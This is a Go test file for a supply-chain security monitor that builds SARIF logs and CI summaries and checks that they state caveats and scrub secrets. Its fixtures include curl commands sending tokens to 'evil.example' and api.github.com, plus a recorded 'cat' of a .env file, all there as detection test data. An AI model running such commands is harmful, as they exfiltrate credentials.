package sarif

import (
	"strings"
	"testing"

	"github.com/buildlens/buildlens/pkg/runschema"
)

func TestStepSummaryStatesObservationLimits(t *testing.T) {
	clean := GenerateStepSummary(runschema.Manifest{
		Status:      "clean",
		AgentHealth: runschema.AgentHealth{EventsSeen: 12},
	})
	for _, want := range []string{"No configured findings", "not proof", "Events observed:** 12", "Coverage & Known Blind Spots", "io_uring_unmonitored"} {
		if !strings.Contains(clean, want) {
			t.Errorf("clean summary missing %q:\n%s", want, clean)
		}
	}

	bytes := uint64(42)
	finding := runschema.Finding{
		Rule:     "TAINTED_EGRESS",
		Severity: "critical",
		Aggregatable: runschema.FindingAgg{
			Package:   runschema.PackageID{Ecosystem: "npm", Name: "demo", Version: "1.0.0"},
			DestHost:  "collector.example",
			FileTier:  "env",
			ElapsedMS: 7,
			BytesSent: &bytes,
		},
		Context: runschema.FindingContext{
			Path:         ".env",
			Dest:         "192.0.2.1:443",
			ProcessChain: []string{"node"},
			Attribution:  runschema.Attribution{Confidence: "probable", Lifecycle: "postinstall"},
		},
	}
	alert := GenerateStepSummary(runschema.Manifest{Status: "findings", Findings: []runschema.Finding{finding}})
	for _, want := range []string{"successful `openat`", "TCP Bytes Accepted", "Package Attribution Confidence", "not proof of data exfiltration", "Coverage & Known Blind Spots"} {
		if !strings.Contains(alert, want) {
			t.Errorf("finding summary missing %q:\n%s", want, alert)
		}
	}
	for _, fake := range []string{"90%", "99%", "50%", "Sensitive File:", "Bytes Sent:**"} {
		if strings.Contains(alert, fake) {
			t.Errorf("finding summary contains unsupported claim %q:\n%s", fake, alert)
		}
	}
}

func TestFromManifestIncludesV2Rules(t *testing.T) {
	m := runschema.Manifest{
		RulesetVersion: "2.0.0",
		Status:         "findings",
		Findings: []runschema.Finding{
			{
				Rule:     "CANARY_TRIGGERED",
				Severity: "critical",
				Aggregatable: runschema.FindingAgg{
					Package:  runschema.PackageID{Ecosystem: "npm", Name: "evil", Version: "1.0.0"},
					FileTier: "canary",
				},
				Context: runschema.FindingContext{
					Path:   "/tmp/buildlens-1/canary/.env.bl_canary",
					Canary: true,
				},
			},
			{
				Rule:     "ALLOWLISTED_HOST_EXFIL",
				Severity: "critical",
				Aggregatable: runschema.FindingAgg{
					Package:  runschema.PackageID{Ecosystem: "npm", Name: "sneaky", Version: "2.0.0"},
					DestHost: "api.github.com",
					FileTier: "env",
				},
				Context: runschema.FindingContext{
					Path: ".env",
				},
			},
		},
	}
	log := FromManifest(m)
	ruleIDs := map[string]bool{}
	for _, r := range log.Runs[0].Tool.Driver.Rules {
		ruleIDs[r.ID] = true
	}
	for _, want := range []string{"CANARY_TRIGGERED", "ALLOWLISTED_HOST_EXFIL"} {
		if !ruleIDs[want] {
			t.Errorf("SARIF rules missing %q", want)
		}
	}
	if !strings.Contains(log.Runs[0].Results[0].Message.Text, "decoy canary") {
		t.Errorf("unexpected canary headline: %s", log.Runs[0].Results[0].Message.Text)
	}
	if !strings.Contains(log.Runs[0].Results[1].Message.Text, "allowlisted/shared host") {
		t.Errorf("unexpected allowlisted headline: %s", log.Runs[0].Results[1].Message.Text)
	}
}

func TestMinimalPublicRepoSummaryOmitsPathsAndCmdline(t *testing.T) {
	bytes := uint64(128)
	m := runschema.Manifest{
		Status: "findings",
		AgentHealth: runschema.AgentHealth{
			EventsSeen: 99,
			Coverage: runschema.Coverage{
				ProbesAttached:  []string{"exec", "openat"},
				KnownBlindSpots: []string{"io_uring_unmonitored"},
			},
		},
		Findings: []runschema.Finding{{
			Rule:     "ALLOWLISTED_HOST_EXFIL",
			Severity: "critical",
			Aggregatable: runschema.FindingAgg{
				Package:   runschema.PackageID{Ecosystem: "npm", Name: "badpkg", Version: "0.1.0"},
				FileTier:  "env",
				DestHost:  "api.github.com",
				BytesSent: &bytes,
			},
			Context: runschema.FindingContext{
				Path:         "/home/runner/work/secret-repo/secret-repo/.env",
				Cwd:          "/home/runner/work/secret-repo/secret-repo",
				Cmdline:      "curl -H 'Authorization: Bearer ghp_1234567890abcdefghij1234567890' https://api.github.com",
				ProcessChain: []string{"/home/runner/work/secret-repo/node", "curl"},
			},
		}},
		Agents: []runschema.AgentActivity{{
			Agent:       "claude",
			Commands:    []string{"cat /home/runner/work/secret-repo/.env"},
			SecretFiles: []string{"/home/runner/work/secret-repo/.env"},
			Hosts:       []string{"api.anthropic.com"},
		}},
	}

	out := GenerateStepSummaryWithOptions(m, SummaryOptions{
		PublicRepo:  true,
		DiffMD:      "### Behavior Diff\n- new host",
		LeastPrivMD: "### Least Privilege\n- drop DEPLOY_KEY",
	})
	for _, want := range []string{"ALLOWLISTED_HOST_EXFIL", "critical", "badpkg@0.1.0", "env", "api.github.com", "128", "io_uring_unmonitored", "Behavior Diff", "Least Privilege"} {
		if !strings.Contains(out, want) {
			t.Errorf("minimal summary missing %q:\n%s", want, out)
		}
	}
	for _, forbid := range []string{"/home/runner/work/secret-repo", "ghp_1234567890", "curl -H", "cat /home/runner"} {
		if strings.Contains(out, forbid) {
			t.Errorf("minimal summary leaked %q:\n%s", forbid, out)
		}
	}
}

func TestVerboseSummaryScrubsSecrets(t *testing.T) {
	m := runschema.Manifest{
		Status: "findings",
		Findings: []runschema.Finding{{
			Rule:     "ENV_EXFIL",
			Severity: "high",
			Aggregatable: runschema.FindingAgg{
				Package:  runschema.PackageID{Ecosystem: "npm", Name: "leaky", Version: "1.0.0"},
				FileTier: "env",
				DestHost: "evil.example",
			},
			Context: runschema.FindingContext{
				Cmdline: "curl --token=ghp_abcdefghijklmnopqrstuvwxyz123456 https://evil.example",
			},
		}},
		Agents: []runschema.AgentActivity{{
			Agent:    "codex",
			Commands: []string{"export AWS_KEY=AKIAIOSFODNN7EXAMPLE"},
		}},
	}
	out := GenerateStepSummary(m)
	for _, forbid := range []string{"ghp_abcdefghijklmnopqrstuvwxyz123456", "AKIAIOSFODNN7EXAMPLE"} {
		if strings.Contains(out, forbid) {
			t.Errorf("verbose summary leaked raw secret %q:\n%s", forbid, out)
		}
	}
}

func TestUnknownPackageOmitsNpmUninstallUnknown(t *testing.T) {
	m := runschema.Manifest{
		Status: "findings",
		Findings: []runschema.Finding{{
			Rule:     "TAINTED_EGRESS",
			Severity: "critical",
			Aggregatable: runschema.FindingAgg{
				Package:  runschema.PackageID{Ecosystem: "unknown", Name: "unknown"},
				FileTier: "git_credential",
				DestHost: "127.0.0.1",
			},
			Context: runschema.FindingContext{
				Path:         "/tmp/gauntlet-02-p9mund8m/.git/config",
				ProcessChain: []string{"bash", "python3"},
			},
		}},
	}
	summary := GenerateStepSummary(m)
	if strings.Contains(summary, "npm uninstall unknown") {
		t.Errorf("summary emitted bogus npm uninstall unknown:\n%s", summary)
	}
	if !strings.Contains(summary, "Identify the responsible dependency") {
		t.Errorf("summary missing unknown-package guidance:\n%s", summary)
	}
	log := FromManifest(m)
	if strings.Contains(log.Runs[0].Results[0].Message.Text, "Remove the dependency") {
		t.Errorf("SARIF message assumed npm dependency for unknown package: %s", log.Runs[0].Results[0].Message.Text)
	}
	if !strings.Contains(log.Runs[0].Results[0].Message.Text, "Identify the responsible dependency") {
		t.Errorf("SARIF message missing unknown-package guidance: %s", log.Runs[0].Results[0].Message.Text)
	}
}
